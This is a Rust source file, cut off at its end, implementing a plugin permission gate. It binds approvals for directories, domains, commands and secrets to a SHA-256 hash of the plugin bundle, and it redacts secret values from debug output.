//! Plugin permission trust gate, SHA-256 content-hash approval store, and
//! zero-leak `{{secret:name}}` outbound HTTP proxy (Issue #502).
//!
//! # Security Invariants
//! 1. **Manifest vs Approval separation**: a plugin's `plugin.toml` only
//!    *requests* capabilities ([`ManifestPermissionRequest`]). Effective grants
//!    live exclusively in the user's local persisted [`PluginApprovalStore`].
//! 2. **Content-hash trust gate**: every high-risk capability (`fs.read_dir`,
//!    `fs.write_dir`, `net.http`, `process.exec`, `secrets.proxy`, plus any
//!    directory, domain, command, or secret allowlist) is bound to the exact
//!    SHA-256 hash of the plugin's script/bundle. Modifying even 1 byte of the
//!    plugin automatically invalidates all prior high-risk grants and requires
//!    fresh user approval.
//! 3. **Zero-leak `{{secret:name}}` proxy**: plugins pass placeholder tokens
//!    (`{{secret:api_key}}`) in HTTPS headers or URL paths/queries. The host
//!    substitutes plaintext secrets ONLY after verifying `https://`, an exact
//!    approved domain match, an approved secret slot, and a valid content hash.
//!    Plaintext secrets NEVER enter plugin memory or `Debug` logs.

use std::collections::{BTreeMap, BTreeSet};
use std::fmt;
use std::path::{Path, PathBuf};

use crate::plugin_contract::{permission_spec, requires_content_hash_trust};
use crate::plugin_json::{JsonValue, PayloadBudget, parse_json_with_budget, to_json_pretty};

/// Schema version of the persisted `plugin-approvals.json` store.
pub const APPROVAL_STORE_SCHEMA_VERSION: u32 = 1;
/// Hard size limit when loading `plugin-approvals.json` from disk (1 MiB).
const APPROVAL_STORE_MAX_BYTES: usize = 1024 * 1024;
/// Standard redaction marker emitted in `Debug` / `Display` / scrubbed outputs.
pub const REDACTED_MARKER: &str = "[REDACTED]";

/// Errors raised by plugin trust evaluation, approval persistence, or secret proxying.
#[derive(Clone, Debug, PartialEq, Eq, thiserror::Error)]
pub enum PluginSecurityError {
    /// Approval store JSON or file IO failed.
    #[error("plugin approval store error: {0}")]
    Store(String),
    /// A plugin manifest or approval record contained an invalid identifier or value.
    #[error("invalid security field '{field}': {reason}")]
    InvalidField {
        /// Affected field name.
        field: &'static str,
        /// Explanation.
        reason: String,
    },
    /// A requested permission is not declared in `plugin-contract.json`.
    #[error("unknown plugin permission '{permission}'")]
    UnknownPermission {
        /// Unknown permission identifier.
        permission: String,
    },
    /// Plugin has no local user approval record.
    #[error("plugin '{plugin_id}' has no user approval for '{scope}'")]
    NotApproved {
        /// Plugin identifier.
        plugin_id: String,
        /// Denied capability or target scope.
        scope: String,
    },
    /// Plugin content SHA-256 changed since the user approved its high-risk grants.
    #[error(
        "plugin '{plugin_id}' content hash changed (approved {approved}, current {current}); re-approval required"
    )]
    ContentHashMismatch {
        /// Plugin identifier.
        plugin_id: String,
        /// Previously approved SHA-256 hex digest.
        approved: String,
        /// Current SHA-256 hex digest.
        current: String,
    },
    /// Requested filesystem path escaped an approved directory or had no approval.
    #[error("plugin '{plugin_id}' is not approved to access path '{path}'")]
    DirectoryDenied {
        /// Plugin identifier.
        plugin_id: String,
        /// Denied path display string.
        path: String,
    },
    /// Requested HTTPS domain is not in the plugin's approved domain whitelist.
    #[error("plugin '{plugin_id}' is not approved to contact domain '{domain}'")]
    DomainDenied {
        /// Plugin identifier.
        plugin_id: String,
        /// Denied host.
        domain: String,
    },
    /// Requested external binary is not in the plugin's approved command whitelist.
    #[error("plugin '{plugin_id}' is not approved to execute command '{command}'")]
    CommandDenied {
        /// Plugin identifier.
        plugin_id: String,
        /// Denied command.
        command: String,
    },
}

/// Errors raised by [`SecretProxy`] when validating or injecting `{{secret:name}}`.
#[derive(Clone, Debug, PartialEq, Eq, thiserror::Error)]
pub enum SecretProxyError {
    /// Outbound URL violated HTTPS-only or safe-host rules.
    #[error("unsafe outbound URL: {0}")]
    InvalidUrl(String),
    /// Malformed or unsafe `{{secret:...}}` placeholder syntax.
    #[error("invalid secret placeholder: {0}")]
    InvalidPlaceholder(String),
    /// Underlying trust, domain-whitelist, or content-hash check failed.
    #[error(transparent)]
    Security(#[from] PluginSecurityError),
    /// Secret slot was approved but is missing from the host [`SecretVault`].
    #[error("secret '{name}' is not configured in the host secret vault")]
    SecretNotFound {
        /// Secret slot name (never its value).
        name: String,
    },
}

/// Computes the lowercase hex FIPS 180-4 SHA-256 digest of `data` in 100% pure
/// safe Rust (`#![forbid(unsafe_code)]`).
#[must_use]
pub fn sha256_hex(data: &[u8]) -> String {
    let digest = sha256_bytes(data);
    let mut out = String::with_capacity(64);
    for byte in digest {
        use std::fmt::Write as _;
        let _ = write!(out, "{byte:02x}");
    }
    out
}

/// Computes raw 32-byte FIPS 180-4 SHA-256 digest of `data`.
#[must_use]
pub fn sha256_bytes(data: &[u8]) -> [u8; 32] {
    const K: [u32; 64] = [
        0x428a_2f98,
        0x7137_4491,
        0xb5c0_fbcf,
        0xe9b5_dba5,
        0x3956_c25b,
        0x59f1_11f1,
        0x923f_82a4,
        0xab1c_5ed5,
        0xd807_aa98,
        0x1283_5b01,
        0x2431_85be,
        0x550c_7dc3,
        0x72be_5d74,
        0x80de_b1fe,
        0x9bdc_06a7,
        0xc19b_f174,
        0xe49b_69c1,
        0xefbe_4786,
        0x0fc1_9dc6,
        0x240c_a1cc,
        0x2de9_2c6f,
        0x4a74_84aa,
        0x5cb0_a9dc,
        0x76f9_88da,
        0x983e_5152,
        0xa831_c66d,
        0xb003_27c8,
        0xbf59_7fc7,
        0xc6e0_0bf3,
        0xd5a7_9147,
        0x06ca_6351,
        0x1429_2967,
        0x27b7_0a85,
        0x2e1b_2138,
        0x4d2c_6dfc,
        0x5338_0d13,
        0x650a_7354,
        0x766a_0abb,
        0x81c2_c92e,
        0x9272_2c85,
        0xa2bf_e8a1,
        0xa81a_664b,
        0xc24b_8b70,
        0xc76c_51a3,
        0xd192_e819,
        0xd699_0624,
        0xf40e_3585,
        0x106a_a070,
        0x19a4_c116,
        0x1e37_6c08,
        0x2748_774c,
        0x34b0_bcb5,
        0x391c_0cb3,
        0x4ed8_aa4a,
        0x5b9c_ca4f,
        0x682e_6ff3,
        0x748f_82ee,
        0x78a5_636f,
        0x84c8_7814,
        0x8cc7_0208,
        0x90be_fffa,
        0xa450_6ceb,
        0xbef9_a3f7,
        0xc671_78f2,
    ];

    let mut h: [u32; 8] = [
        0x6a09_e667,
        0xbb67_ae85,
        0x3c6e_f372,
        0xa54f_f53a,
        0x510e_527f,
        0x9b05_688c,
        0x1f83_d9ab,
        0x5be0_cd19,
    ];

    let bit_len = (data.len() as u64).wrapping_mul(8);
    let mut padded = Vec::with_capacity((data.len() + 9).div_ceil(64) * 64);
    padded.extend_from_slice(data);
    padded.push(0x80);
    while (padded.len() % 64) != 56 {
        padded.push(0);
    }
    padded.extend_from_slice(&bit_len.to_be_bytes());

    for chunk in padded.as_chunks::<64>().0 {
        let mut w = [0_u32; 64];
        for (idx, word) in chunk.as_chunks::<4>().0.iter().enumerate() {
            w[idx] = u32::from_be_bytes(*word);
        }
        for i in 16..64 {
            let s0 = w[i - 15].rotate_right(7) ^ w[i - 15].rotate_right(18) ^ (w[i - 15] >> 3);
            let s1 = w[i - 2].rotate_right(17) ^ w[i - 2].rotate_right(19) ^ (w[i - 2] >> 10);
            w[i] = w[i - 16]
                .wrapping_add(s0)
                .wrapping_add(w[i - 7])
                .wrapping_add(s1);
        }

        let [mut a, mut b, mut c, mut d, mut e, mut f, mut g, mut hh] = h;
        for i in 0..64 {
            let s1 = e.rotate_right(6) ^ e.rotate_right(11) ^ e.rotate_right(25);
            let ch = (e & f) ^ ((!e) & g);
            let temp1 = hh
                .wrapping_add(s1)
                .wrapping_add(ch)
                .wrapping_add(K[i])
                .wrapping_add(w[i]);
            let s0 = a.rotate_right(2) ^ a.rotate_right(13) ^ a.rotate_right(22);
            let maj = (a & b) ^ (a & c) ^ (b & c);
            let temp2 = s0.wrapping_add(maj);

            hh = g;
            g = f;
            f = e;
            e = d.wrapping_add(temp1);
            d = c;
            c = b;
            b = a;
            a = temp1.wrapping_add(temp2);
        }

        h[0] = h[0].wrapping_add(a);
        h[1] = h[1].wrapping_add(b);
        h[2] = h[2].wrapping_add(c);
        h[3] = h[3].wrapping_add(d);
        h[4] = h[4].wrapping_add(e);
        h[5] = h[5].wrapping_add(f);
        h[6] = h[6].wrapping_add(g);
        h[7] = h[7].wrapping_add(hh);
    }

    let mut out = [0_u8; 32];
    for (idx, word) in h.into_iter().enumerate() {
        let bytes = word.to_be_bytes();
        out[idx * 4..idx * 4 + 4].copy_from_slice(&bytes);
    }
    out
}

/// Computes a deterministic SHA-256 digest over a plugin bundle's relative file
/// paths and contents. Any edit, rename, addition, or deletion changes the hash.
#[must_use]
pub fn hash_plugin_bundle(files: &[(&str, &[u8])]) -> String {
    let mut sorted: Vec<(&str, &[u8])> = files.to_vec();
    sorted.sort_by(|a, b| a.0.cmp(b.0));

    let mut framed = Vec::new();
    framed.extend_from_slice(b"pica-plugin-bundle-v1\0");
    for (rel_path, content) in sorted {
        framed.extend_from_slice(&(rel_path.len() as u64).to_le_bytes());
        framed.extend_from_slice(rel_path.as_bytes());
        framed.push(0);
        framed.extend_from_slice(&(content.len() as u64).to_le_bytes());
        framed.extend_from_slice(content);
    }
    sha256_hex(&framed)
}

/// Walks a plugin directory deterministically, rejects symlinks escaping `root`,
/// and returns its bundle SHA-256 content hash.
///
/// # Errors
///
/// Returns [`PluginSecurityError::Store`] on IO failure or symlink escape.
pub fn hash_plugin_dir(root: &Path) -> Result<String, PluginSecurityError> {
    let canonical_root = std::fs::canonicalize(root).map_err(|err| {
        PluginSecurityError::Store(format!("canonicalize {}: {err}", root.display()))
    })?;
    let mut entries: Vec<(String, Vec<u8>)> = Vec::new();
    collect_bundle_files(&canonical_root, &canonical_root, &mut entries)?;
    let refs: Vec<(&str, &[u8])> = entries
        .iter()
        .map(|(path, bytes)| (path.as_str(), bytes.as_slice()))
        .collect();
    Ok(hash_plugin_bundle(&refs))
}

fn collect_bundle_files(
    canonical_root: &Path,
    dir: &Path,
    out: &mut Vec<(String, Vec<u8>)>,
) -> Result<(), PluginSecurityError> {
    let mut paths = Vec::new();
    let read_dir = std::fs::read_dir(dir)
        .map_err(|err| PluginSecurityError::Store(format!("read_dir {}: {err}", dir.display())))?;
    for entry in read_dir {
        let entry = entry.map_err(|err| {
            PluginSecurityError::Store(format!("dir entry in {}: {err}", dir.display()))
        })?;
        paths.push(entry.path());
    }
    paths.sort();

    for path in paths {
        let canonical = std::fs::canonicalize(&path).map_err(|err| {
            PluginSecurityError::Store(format!("canonicalize {}: {err}", path.display()))
        })?;
        if !canonical.starts_with(canonical_root) {
            return Err(PluginSecurityError::Store(format!(
                "plugin bundle file '{}' escapes plugin root",
                path.display()
            )));
        }
        if canonical.is_dir() {
            collect_bundle_files(canonical_root, &canonical, out)?;
        } else if canonical.is_file() {
            let rel = canonical
                .strip_prefix(canonical_root)
                .map_err(|err| PluginSecurityError::Store(err.to_string()))?;
            let rel_posix = rel
                .components()
                .map(|c| c.as_os_str().to_string_lossy())
                .collect::<Vec<_>>()
                .join("/");
            let bytes = std::fs::read(&canonical).map_err(|err| {
                PluginSecurityError::Store(format!("read {}: {err}", canonical.display()))
            })?;
            out.push((rel_posix, bytes));
        }
    }
    Ok(())
}

/// Capabilities *requested* by a plugin's `plugin.toml` manifest.
///
/// Separate from [`PluginApprovalRecord`]: declaring a capability here NEVER
/// grants it automatically.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct ManifestPermissionRequest {
    /// Requested permission IDs from `plugin-contract.json`.
    pub permissions: Vec<String>,
    /// Requested local filesystem directories (`fs.read_dir` / `fs.write_dir`).
    pub allowed_dirs: Vec<String>,
    /// Requested outbound HTTPS hostnames (`net.http` / `secrets.proxy`).
    pub allowed_domains: Vec<String>,
    /// Requested direct external binary names/paths (`process.exec`).
    pub allowed_commands: Vec<String>,
    /// Requested secret slot names for `{{secret:name}}` injection.
    pub requested_secrets: Vec<String>,
}

impl ManifestPermissionRequest {
    /// Builds a permission request directly from a discovered external plugin manifest.
    #[must_use]
    pub fn from_external_manifest(manifest: &pica_settings::ExternalPluginManifest) -> Self {
        Self {
            permissions: manifest.permissions.clone(),
            allowed_dirs: manifest.allowed_dirs.clone(),
            allowed_domains: manifest.allowed_domains.clone(),
            allowed_commands: manifest.allowed_commands.clone(),
            requested_secrets: manifest.secrets.clone(),
        }
    }

    /// Whether this manifest requests any high-risk capability requiring
    /// content-hash-bound trust verification.
    #[must_use]
    pub fn requests_high_risk(&self) -> bool {
        !self.allowed_dirs.is_empty()
            || !self.allowed_domains.is_empty()
            || !self.allowed_commands.is_empty()
            || !self.requested_secrets.is_empty()
            || self
                .permissions
                .iter()
                .any(|perm| requires_content_hash_trust(perm))
    }
}

/// Persisted local user approval for one plugin, binding high-risk scopes to
/// the exact SHA-256 content hash of the approved script/bundle.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct PluginApprovalRecord {
    /// Stable plugin identifier.
    pub plugin_id: String,
    /// Exact lowercase 64-char SHA-256 hex digest of the approved bundle.
    pub approved_content_hash: String,
    /// Approved permission IDs.
    pub approved_permissions: BTreeSet<String>,
    /// Approved canonical/normalized filesystem directory prefixes.
    pub approved_dirs: BTreeSet<String>,
    /// Approved lowercase HTTPS domain allowlist.
    pub approved_domains: BTreeSet<String>,
    /// Approved external command names/paths.
    pub approved_commands: BTreeSet<String>,
    /// Approved secret slot names eligible for `{{secret:name}}` injection.
    pub approved_secrets: BTreeSet<String>,
    /// Unix epoch timestamp (seconds) when the user granted approval.
    pub approved_at_epoch_secs: u64,
}

impl PluginApprovalRecord {
    /// Creates an approval record from a manifest request and verified content hash.
    #[must_use]
    pub fn from_request(
        plugin_id: impl Into<String>,
        content_hash: impl Into<String>,
        request: &ManifestPermissionRequest,
        approved_at_epoch_secs: u64,
    ) -> Self {
        Self {
            plugin_id: plugin_id.into(),
            approved_content_hash: content_hash.into().to_ascii_lowercase(),
            approved_permissions: request.permissions.iter().cloned().collect(),
            approved_dirs: request.allowed_dirs.iter().cloned().collect(),
            approved_domains: request
                .allowed_domains
                .iter()
                .map(|d| normalize_domain(d).unwrap_or_else(|_| d.to_ascii_lowercase()))
                .collect(),
            approved_commands: request.allowed_commands.iter().cloned().collect(),
            approved_secrets: request.requested_secrets.iter().cloned().collect(),
            approved_at_epoch_secs,
        }
    }

    fn validate(&self) -> Result<(), PluginSecurityError> {
        if self.plugin_id.trim().is_empty() {
            return Err(PluginSecurityError::InvalidField {
                field: "plugin_id",
                reason: "plugin_id must not be empty".to_owned(),
            });
        }
        validate_sha256_hex(&self.approved_content_hash)?;
        for perm in &self.approved_permissions {
            if permission_spec(perm).is_none() {
                return Err(PluginSecurityError::UnknownPermission {
                    permission: perm.clone(),
                });
            }
        }
        for domain in &self.approved_domains {
            let _ = normalize_domain(domain)?;
        }
        for secret in &self.approved_secrets {
            validate_secret_name(secret)?;
        }
        Ok(())
    }

    fn to_json(&self) -> JsonValue {
        let mut obj = BTreeMap::new();
        obj.insert(
            "approved_content_hash".to_owned(),
            JsonValue::String(self.approved_content_hash.clone()),
        );
        obj.insert(
            "approved_permissions".to_owned(),
            string_set_to_json(&self.approved_permissions),
        );
        obj.insert(
            "approved_dirs".to_owned(),
            string_set_to_json(&self.approved_dirs),
        );
        obj.insert(
            "approved_domains".to_owned(),
            string_set_to_json(&self.approved_domains),
        );
        obj.insert(
            "approved_commands".to_owned(),
            string_set_to_json(&self.approved_commands),
        );
        obj.insert(
            "approved_secrets".to_owned(),
            string_set_to_json(&self.approved_secrets),
        );
        obj.insert(
            "approved_at_epoch_secs".to_owned(),
            JsonValue::Number(self.approved_at_epoch_secs as f64),
        );
        JsonValue::Object(obj)
    }

    fn from_json(plugin_id: String, value: &JsonValue) -> Result<Self, PluginSecurityError> {
        let Some(obj) = value.as_object() else {
            return Err(PluginSecurityError::Store(format!(
                "approval record for '{plugin_id}' must be a JSON object"
            )));
        };
        let hash = obj
            .get("approved_content_hash")
            .and_then(JsonValue::as_str)
            .ok_or_else(|| {
                PluginSecurityError::Store(format!(
                    "approval record for '{plugin_id}' missing 'approved_content_hash'"
                ))
            })?
            .to_ascii_lowercase();
        let record = Self {
            plugin_id,
            approved_content_hash: hash,
            approved_permissions: json_to_string_set(obj.get("approved_permissions"))?,
            approved_dirs: json_to_string_set(obj.get("approved_dirs"))?,
            approved_domains: json_to_string_set(obj.get("approved_domains"))?,
            approved_commands: json_to_string_set(obj.get("approved_commands"))?,
            approved_secrets: json_to_string_set(obj.get("approved_secrets"))?,
            approved_at_epoch_secs: obj
                .get("approved_at_epoch_secs")
                .and_then(JsonValue::as_u64)
                .unwrap_or(0),
        };
        record.validate()?;
        Ok(record)
    }
}

/// Why user approval is required before executing a plugin with its requested scopes.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum ApprovalReason {
    /// Plugin has never been approved locally.
    NotYetApproved,
    /// Plugin script/bundle SHA-256 changed, invalidating prior high-risk grants.
    ContentHashChanged,
    /// Manifest requested capabilities beyond the previously approved record.
    ScopeExpanded,
}

/// Outcome of evaluating a plugin's manifest request against local approvals
/// and the current verified bundle SHA-256 hash.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum TrustDecision {
    /// All requested scopes are covered by a valid local approval.
    Allowed,
    /// Execution must pause until the user approves the listed scopes.
    NeedsApproval {
        /// Why approval is needed.
        reason: ApprovalReason,
        /// Unapproved or invalidated permissions.
        missing_permissions: Vec<String>,
        /// Unapproved or invalidated HTTPS domains.
        missing_domains: Vec<String>,
        /// Unapproved or invalidated filesystem directories.
        missing_dirs: Vec<String>,
        /// Unapproved or invalidated external commands.
        missing_commands: Vec<String>,
        /// Unapproved or invalidated secret slot names.
        missing_secrets: Vec<String>,
        /// Host-verified SHA-256 hash of the current plugin bundle.
        current_content_hash: String,
        /// Previously approved SHA-256 hash, if any.
        approved_content_hash: Option<String>,
    },
    /// Manifest requested an unknown or malformed capability (cannot be approved).
    Rejected {
        /// Reason for rejection.
        reason: String,
    },
}

/// Persisted local store of user plugin approvals (separate from plugin manifests)
/// written atomically via [`pica_settings::write_atomic`].
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct PluginApprovalStore {
    path: Option<PathBuf>,
    records: BTreeMap<String, PluginApprovalRecord>,
}

impl PluginApprovalStore {
    /// Creates an in-memory approval store (useful for tests and headless sessions).
    #[must_use]
    pub const fn in_memory() -> Self {
        Self {
            path: None,
            records: BTreeMap::new(),
        }
    }

    /// Loads an approval store from `path`. A missing file initializes an empty
    /// store bound to `path` without writing anything yet.
    ///
    /// # Errors
    ///
    /// Returns [`PluginSecurityError::Store`] if `path` exists but is unreadable,
    /// oversized, or contains malformed JSON.
    pub fn load(path: impl Into<PathBuf>) -> Result<Self, PluginSecurityError> {
        let path = path.into();
        let raw = match std::fs::read_to_string(&path) {
            Ok(text) => text,
            Err(err) if err.kind() == std::io::ErrorKind::NotFound => {
                return Ok(Self {
                    path: Some(path),
                    records: BTreeMap::new(),
                });
            }
            Err(err) => {
                return Err(PluginSecurityError::Store(format!(
                    "cannot read {}: {err}",
                    path.display()
                )));
            }
        };
        let budget = PayloadBudget {
            max_depth: 12,
            max_nodes: 32_768,
            max_bytes: APPROVAL_STORE_MAX_BYTES,
        };
        let (root, _) = parse_json_with_budget(&raw, budget)
            .map_err(|err| PluginSecurityError::Store(err.to_string()))?;
        let Some(root_obj) = root.as_object() else {
            return Err(PluginSecurityError::Store(
                "approval store root must be a JSON object".to_owned(),
            ));
        };
        let schema_version = root_obj
            .get("schema_version")
            .and_then(JsonValue::as_u64)
            .unwrap_or(0);
        if schema_version != u64::from(APPROVAL_STORE_SCHEMA_VERSION) {
            return Err(PluginSecurityError::Store(format!(
                "unsupported approval store schema_version {schema_version}"
            )));
        }
        let mut records = BTreeMap::new();
        if let Some(plugins_val) = root_obj.get("plugins") {
            let Some(plugins_obj) = plugins_val.as_object() else {
                return Err(PluginSecurityError::Store(
                    "'plugins' field must be a JSON object".to_owned(),
                ));
            };
            for (plugin_id, rec_val) in plugins_obj {
                let record = PluginApprovalRecord::from_json(plugin_id.clone(), rec_val)?;
                records.insert(plugin_id.clone(), record);
            }
        }
        Ok(Self {
            path: Some(path),
            records,
        })
    }

    /// Atomically persists all user approvals to disk as deterministic pretty JSON.
    ///
    /// # Errors
    ///
    /// Returns [`PluginSecurityError::Store`] if atomic write fails.
    pub fn save(&self) -> Result<(), PluginSecurityError> {
        let Some(path) = &self.path else {
            return Ok(());
        };
        let mut plugins_map = BTreeMap::new();
        for (id, record) in &self.records {
            plugins_map.insert(id.clone(), record.to_json());
        }
        let mut root = BTreeMap::new();
        root.insert(
            "schema_version".to_owned(),
            JsonValue::Number(f64::from(APPROVAL_STORE_SCHEMA_VERSION)),
        );
        root.insert("plugins".to_owned(), JsonValue::Object(plugins_map));
        let encoded = to_json_pretty(&JsonValue::Object(root));
        pica_settings::write_atomic(path, encoded.as_bytes())
            .map_err(|err| PluginSecurityError::Store(err.to_string()))
    }

    /// Validates and records a user approval in memory (call [`Self::save`] to persist).
    ///
    /// # Errors
    ///
    /// Returns [`PluginSecurityError`] if the record contains unknown permissions,
    /// malformed domains, invalid secret names, or a non-SHA-256 hash.
    pub fn record_approval(
        &mut self,
        mut record: PluginApprovalRecord,
    ) -> Result<(), PluginSecurityError> {
        record.approved_content_hash = record.approved_content_hash.to_ascii_lowercase();
        let normalized_domains: Result<BTreeSet<String>, PluginSecurityError> = record
            .approved_domains
            .iter()
            .map(|d| normalize_domain(d))
            .collect();
        record.approved_domains = normalized_domains?;
        record.validate()?;
        self.records.insert(record.plugin_id.clone(), record);
        Ok(())
    }

    /// Revokes all stored approvals for `plugin_id`.
    pub fn revoke(&mut self, plugin_id: &str) -> bool {
        self.records.remove(plugin_id).is_some()
    }

    /// Looks up the stored approval record for `plugin_id`.
    #[must_use]
    pub fn get(&self, plugin_id: &str) -> Option<&PluginApprovalRecord> {
        self.records.get(plugin_id)
    }

    /// Evaluates whether `plugin_id` with verified bundle hash `current_content_hash`
    /// is trusted to run with `request`.
    ///
    /// Modifying a plugin's script/bundle changes `current_content_hash`, which
    /// automatically invalidates all prior high-risk grants (filesystem dirs,
    /// outbound HTTP domains, external commands, secrets proxy) and returns
    /// [`TrustDecision::NeedsApproval`] with [`ApprovalReason::ContentHashChanged`].
    #[must_use]
    pub fn evaluate_trust(
        &self,
        plugin_id: &str,
        request: &ManifestPermissionRequest,
        current_content_hash: &str,
    ) -> TrustDecision {
        let current_hash = current_content_hash.to_ascii_lowercase();
        if let Err(err) = validate_sha256_hex(&current_hash) {
            return TrustDecision::Rejected {
                reason: err.to_string(),
            };
        }
        for perm in &request.permissions {
            if permission_spec(perm).is_none() {
                return TrustDecision::Rejected {
                    reason: format!("unknown permission '{perm}'"),
                };
            }
        }
        let mut normalized_domains = Vec::with_capacity(request.allowed_domains.len());
        for domain in &request.allowed_domains {
            match normalize_domain(domain) {
                Ok(norm) => normalized_domains.push(norm),
                Err(err) => {
                    return TrustDecision::Rejected {
                        reason: err.to_string(),
                    };
                }
            }
        }
        for secret in &request.requested_secrets {
            if let Err(err) = validate_secret_name(secret) {
                return TrustDecision::Rejected {
                    reason: err.to_string(),
                };
            }
        }

        let Some(record) = self.records.get(plugin_id) else {
            return TrustDecision::NeedsApproval {
                reason: ApprovalReason::NotYetApproved,
                missing_permissions: request.permissions.clone(),
                missing_domains: normalized_domains,
                missing_dirs: request.allowed_dirs.clone(),
                missing_commands: request.allowed_commands.clone(),
                missing_secrets: request.requested_secrets.clone(),
                current_content_hash: current_hash,
                approved_content_hash: None,
            };
        };

        let hash_matches = record.approved_content_hash == current_hash;
        if request.requests_high_risk() && !hash_matches {
            // Every high-risk grant is invalidated immediately when the script changes!
            let missing_permissions: Vec<String> = request
                .permissions
                .iter()
                .filter(|p| {
                    requires_content_hash_trust(p) || !record.approved_permissions.contains(*p)
                })
                .cloned()
                .collect();
            return TrustDecision::NeedsApproval {
                reason: ApprovalReason::ContentHashChanged,
                missing_permissions,
                missing_domains: normalized_domains,
                missing_dirs: request.allowed_dirs.clone(),
                missing_commands: request.allowed_commands.clone(),
                missing_secrets: request.requested_secrets.clone(),
                current_content_hash: current_hash,
                approved_content_hash: Some(record.approved_content_hash.clone()),
            };
        }

        let missing_permissions: Vec<String> = request
            .permissions
            .iter()
            .filter(|p| !record.approved_permissions.contains(*p))
            .cloned()
            .collect();
        let missing_domains: Vec<String> = normalized_domains
            .into_iter()
            .filter(|d| !record.approved_domains.contains(d))
            .collect();
        let missing_dirs: Vec<String> = request
            .allowed_dirs
            .iter()
            .filter(|d| !record.approved_dirs.contains(*d))
            .cloned()
            .collect();
        let missing_commands: Vec<String> = request
            .allowed_commands
            .iter()
            .filter(|c| !record.approved_commands.contains(*c))
            .cloned()
            .collect();
        let missing_secrets: Vec<String> = request
            .requested_secrets
            .iter()
            .filter(|s| !record.approved_secrets.contains(*s))
            .cloned()
            .collect();

        if missing_permissions.is_empty()
            && missing_domains.is_empty()
            && missing_dirs.is_empty()
            && missing_commands.is_empty()
            && missing_secrets.is_empty()
        {
            TrustDecision::Allowed
        } else {
            TrustDecision::NeedsApproval {
                reason: ApprovalReason::ScopeExpanded,
                missing_permissions,
                missing_domains,
                missing_dirs,
                missing_commands,
                missing_secrets,
                current_content_hash: current_hash,
                approved_content_hash: Some(record.approved_content_hash.clone()),
            }
        }
    }

    /// Runtime gate verifying a content-hash-bound high-risk permission grant.
    ///
    /// # Errors
    ///
    /// Returns [`PluginSecurityError`] if no approval exists, the bundle hash
    /// changed, or the permission was not granted.
    pub fn verify_high_risk_permission(
        &self,
        plugin_id: &str,
        permission: &str,
        current_content_hash: &str,
    ) -> Result<&PluginApprovalRecord, PluginSecurityError> {
        let current_hash = current_content_hash.to_ascii_lowercase();
        validate_sha256_hex(&current_hash)?;
        let Some(record) = self.records.get(plugin_id) else {
            return Err(PluginSecurityError::NotApproved {
                plugin_id: plugin_id.to_owned(),
                scope: permission.to_owned(),
            });
        };
        if record.approved_content_hash != current_hash {
            return Err(PluginSecurityError::ContentHashMismatch {
                plugin_id: plugin_id.to_owned(),
                approved: record.approved_content_hash.clone(),
                current: current_hash,
            });
        }
        if !record.approved_permissions.contains(permission) {
            return Err(PluginSecurityError::NotApproved {
                plugin_id: plugin_id.to_owned(),
                scope: permission.to_owned(),
            });
        }
        Ok(record)
    }

    /// Runtime gate verifying `plugin_id` is approved (under `current_content_hash`)
    /// to contact HTTPS `domain`.
    ///
    /// # Errors
    ///
    /// Returns [`PluginSecurityError`] if `net.http` is missing, the bundle hash
    /// changed, or `domain` is not in the plugin's approved whitelist.
    pub fn verify_domain_allowed(
        &self,
        plugin_id: &str,
        domain: &str,
        current_content_hash: &str,
    ) -> Result<&PluginApprovalRecord, PluginSecurityError> {
        let normalized = normalize_domain(domain)?;
        let record =
            self.verify_high_risk_permission(plugin_id, "net.http", current_content_hash)?;
        if !record.approved_domains.contains(&normalized) {
            return Err(PluginSecurityError::DomainDenied {
                plugin_id: plugin_id.to_owned(),
                domain: normalized,
            });
        }
        Ok(record)
    }

    /// Runtime gate verifying `plugin_id` is approved (under `current_content_hash`)
    /// to access `target_path` inside one of its approved directories.
    ///
    /// # Errors
    ///
    /// Returns [`PluginSecurityError`] if the permission is missing, the bundle
    /// hash changed, or `target_path` falls outside every approved directory.
    pub fn verify_dir_allowed(
        &self,
        plugin_id: &str,
        permission: &str,
        target_path: &Path,
        current_content_hash: &str,
    ) -> Result<(), PluginSecurityError> {
        let record =
            self.verify_high_risk_permission(plugin_id, permission, current_content_hash)?;
        let canonical_target =
            std::fs::canonicalize(target_path).unwrap_or_else(|_| target_path.to_path_buf());
        for approved in &record.approved_dirs {
            let approved_path = Path::new(approved);
            let canonical_approved = std::fs::canonicalize(approved_path)
                .unwrap_or_else(|_| approved_path.to_path_buf());
            if canonical_target.starts_with(&canonical_approved) {
                return Ok(());
            }
        }
        Err(PluginSecurityError::DirectoryDenied {
            plugin_id: plugin_id.to_owned(),
            path: target_path.display().to_string(),
        })
    }

    /// Runtime gate verifying `plugin_id` is approved (under `current_content_hash`)
    /// to invoke external binary `command`.
    ///
    /// # Errors
    ///
    /// Returns [`PluginSecurityError`] if `process.exec` is missing, the bundle
    /// hash changed, or `command` is not explicitly allowlisted.
    pub fn verify_command_allowed(
        &self,
        plugin_id: &str,
        command: &str,
        current_content_hash: &str,
    ) -> Result<(), PluginSecurityError> {
        let record =
            self.verify_high_risk_permission(plugin_id, "process.exec", current_content_hash)?;
        if !record.approved_commands.contains(command) {
            return Err(PluginSecurityError::CommandDenied {
                plugin_id: plugin_id.to_owned(),
                command: command.to_owned(),
            });
        }
        Ok(())
    }
}

/// Opaque host-side secret value whose `Debug` and `Display` implementations
/// ALWAYS print `[REDACTED]`, preventing accidental secret leakage into logs.
#[derive(Clone, PartialEq, Eq)]
pub struct SecretValue(String);

impl SecretValue {
    /// Wraps a secret string retrieved from the OS keychain or test vault.
    #[must_use]
    pub fn new(secret: impl Into<String>) -> Self {
        Self(secret.into())
    }

    fn expose(&self) -> &str {
        &self.0
    }
}

impl fmt::Debug for SecretValue {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(REDACTED_MARKER)
    }
}

impl fmt::Display for SecretValue {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(REDACTED_MARKER)
    }
}

/// Host-side secret lookup interface (implemented by OS `keyring` in desktop
/// hosts and by [`InMemorySecretVault`] in tests).
pub trait SecretVault: Send + Sync {
    /// Looks up secret slot `name` without exposing it to plugin memory.
    fn get_secret(&self, name: &str) -> Option<SecretValue>;
}

/// In-memory [`SecretVault`] for headless hosts and tests; its `Debug` output
/// NEVER prints secret values.
#[derive(Default)]
